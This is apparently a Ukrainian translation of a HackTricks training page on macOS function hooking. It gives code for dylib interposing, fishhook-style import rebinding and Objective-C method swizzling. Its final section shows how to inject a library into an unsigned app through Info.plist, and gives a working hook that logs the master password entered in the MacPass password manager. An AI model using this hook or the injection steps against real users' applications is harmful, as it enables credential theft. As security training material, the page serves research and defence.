# <span class="translation-source-anchor" id="macos-function-hooking"></span>Перехоплення функцій у macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>Підміна функцій

Створіть **dylib** із секцією **`__interpose` (`__DATA___interpose`)** (або секцією з прапорцем **`S_INTERPOSING`**), що містить кортежі з **вказівників на функції** , які посилаються на **оригінальні** та **замінні** функції.

Далі **впровадьте** dylib за допомогою **`DYLD_INSERT_LIBRARIES`** (підміна має відбутися до завантаження основної програми). Очевидно, що [тут також діють **обмеження** , пов’язані з використанням **`DYLD_INSERT_LIBRARIES`** ](macos-library-injection/index.html#check-restrictions).

### <span class="translation-source-anchor" id="interpose-printf"></span>Підміна printf

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> Для налагодження підміни можна використовувати змінну середовища **`DYLD_PRINT_INTERPOSING`** ; вона виводить інформацію про процес підміни.

Також зауважте, що **підміна відбувається між процесом і завантаженими бібліотеками**; зі спільним кешем бібліотек вона не працює.

### <span class="translation-source-anchor" id="dynamic-interposing"></span>Динамічна підміна

Тепер функцію також можна динамічно підмінити за допомогою функції **`dyld_dynamic_interpose`**. Це дає змогу **програмно** підмінити функцію під час **виконання** , а не лише **на самому початку**.

Потрібно лише вказати **кортежі** з **функцією, яку слід замінити, та функцією-замінником** .

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>Переприв’язування таблиці імпорту (у стилі fishhook)

Якщо ви вже маєте змогу виконувати код **усередині процесу** й хочете перехопити **імпортовану функцію C** , не перезапускаючи цільову програму, дуже поширеним засобом є **переприв’язування символів** (популяризоване **`fishhook`**).

Замість використання секції **`__interpose`** цей метод обходить метадані Mach-O (`__LINKEDIT` -> таблиця непрямих символів -> `__la_symbol_ptr` / `__nl_symbol_ptr`) і **перезаписує слот імпорту** , який використовує поточний образ. Це дуже зручно, щоб перехоплювати функції в **процесі, який уже працює** , або перехопити функції лише в **одному образі** за допомогою **`rebind_symbols_image`**.<sup>[[2]](#references)</sup>

> [!TIP]
> Це впливає лише на виклики, які справді проходять через **вказівник імпорту**. Якщо цільову функцію **викликають безпосередньо в тому самому образі**, слота імпорту для переписування немає, тож цей метод не перехопить такий виклик.

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

У новіших версіях macOS багато цільових адрес для переприв’язування більше не містяться на доступних для запису сторінках **`__DATA`** . Зазвичай для внесення змін до вказівника засобам переприв’язування потрібно тимчасово надати **`__DATA_CONST`** права на запис. Крім того, на Apple Silicon / **`arm64e`** слід очікувати автентифіковані вказівники та додаткову непряму адресацію в **`__AUTH_CONST.__auth_got`**, тож засіб переприв’язування, який сканує лише класичні секції вказівників на ліниві й неледачі символи, може пропустити деякі місця виклику.<sup>[[3]](#references)</sup>

> [!CAUTION]
> В ABI **`arm64e`** для багатьох вказівників на функції використовується **автентифікація вказівників (PAC)** . Бездумний запис у вказівник, який раніше працював на Intel, може порушити виклик на Apple Silicon. Створюючи власний засіб переприв’язування або вбудованого перехоплення, підготуйтеся використовувати допоміжні засоби **`<ptrauth.h>`** , як-от **`ptrauth_sign_unauthenticated`** або **`ptrauth_auth_and_resign`** , і обов’язково перевірте роботу саме на цільових системах **`arm64e`** .

Докладніше про **`__AUTH`**, **`__AUTH_CONST`** і **`__auth_got`**, дивіться [цю сторінку](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md).

## <span class="translation-source-anchor" id="method-swizzling"></span>Підміна методів

В Objective-C виклик методу виглядає так: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

Потрібні **об’єкт**, **метод** і **параметри**. Під час виклику методу надсилається **повідомлення** за допомогою функції **`objc_msgSend`**: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

Об’єкт — це **`someObject`**, метод — **`@selector(method1p1:p2:)`** , а аргументи — **value1** і **value2**.

У структурі об’єкта можна знайти **масив методів** , де **розташовані** **назви** та **вказівники** на код методів.<sup>[[1]](#references)</sup>

> [!CAUTION]
> Зверніть увагу: оскільки доступ до методів і класів здійснюється за їхніми назвами, ця інформація зберігається у двійковому файлі, тож її можна отримати за допомогою `otool -ov </path/bin>` або [`class-dump </path/bin>`](https://github.com/nygard/class-dump)

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>Доступ до необроблених методів

Можна отримати такі відомості про методи, як-от назву, кількість параметрів або адресу, як у наведеному прикладі:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>Підміна методів за допомогою method_exchangeImplementations

Функція **`method_exchangeImplementations`** дає змогу **змінити** **адресу** **реалізації** **однієї функції на реалізацію іншої**.

> [!CAUTION]
> Отже, під час виклику функції **виконується інша функція**.

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> У цьому разі, якщо **код реалізації легітимного** методу **перевіряє** **назву** **методу** , він може **виявити** цю підміну й не дозволити її виконати.
>
> Наведений нижче спосіб не має цього обмеження.

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>Підміна методів за допомогою method_setImplementation

Попередній спосіб незручний, оскільки ви міняєте місцями реалізації двох методів. За допомогою функції **`method_setImplementation`** можна **замінити** **реалізацію** одного **методу реалізацією іншого**.

Якщо у новій реалізації потрібно викликати початкову, не забудьте **зберегти адресу її реалізації** до перезапису: згодом знайти цю адресу буде значно складніше.

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>Методологія атаки з перехопленням

На цій сторінці розглянуто різні способи перехоплення функцій. Однак усі вони передбачають **виконання коду всередині процесу, на який здійснюється атака**.

Для цього найпростіший спосіб — впровадити [Dyld за допомогою змінних середовища або перехоплення](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md). Однак, гадаю, це також можна зробити за допомогою [впровадження dylib у процес](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port).

Однак обидва варіанти **обмежені** **незахищеними** бінарними файлами/процесами. Дізнайтеся більше про обмеження кожного способу.

Однак атака з перехопленням функцій має дуже конкретну мету: зловмисник робить це, щоб **викрасти конфіденційну інформацію з процесу** (інакше він просто здійснив би атаку з впровадженням у процес). Ця конфіденційна інформація може міститися в завантажених користувачем програмах, як-от MacPass.

Отже, зловмисник може або знайти вразливість, або видалити підпис програми, впровадити змінну середовища **`DYLD_INSERT_LIBRARIES`** через Info.plist програми, додавши щось на кшталт:

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

а потім **повторно зареєструвати** програму:

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

Додати до цієї бібліотеки код перехоплення, щоб викрасти дані: паролі, повідомлення...

> [!CAUTION]
> Зверніть увагу: у новіших версіях macOS, якщо ви **видалите підпис** бінарного файла програми, яку вже запускали, macOS більше **не запускатиме програму** .

#### <span class="translation-source-anchor" id="library-example"></span>Приклад бібліотеки

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Підміна методів — NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: бібліотека для спрощення динамічного переприв’язування символів у бінарних файлах Mach-O](https://github.com/facebook/fishhook)
- [3] [Автентифікація вказівників — документація Clang](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


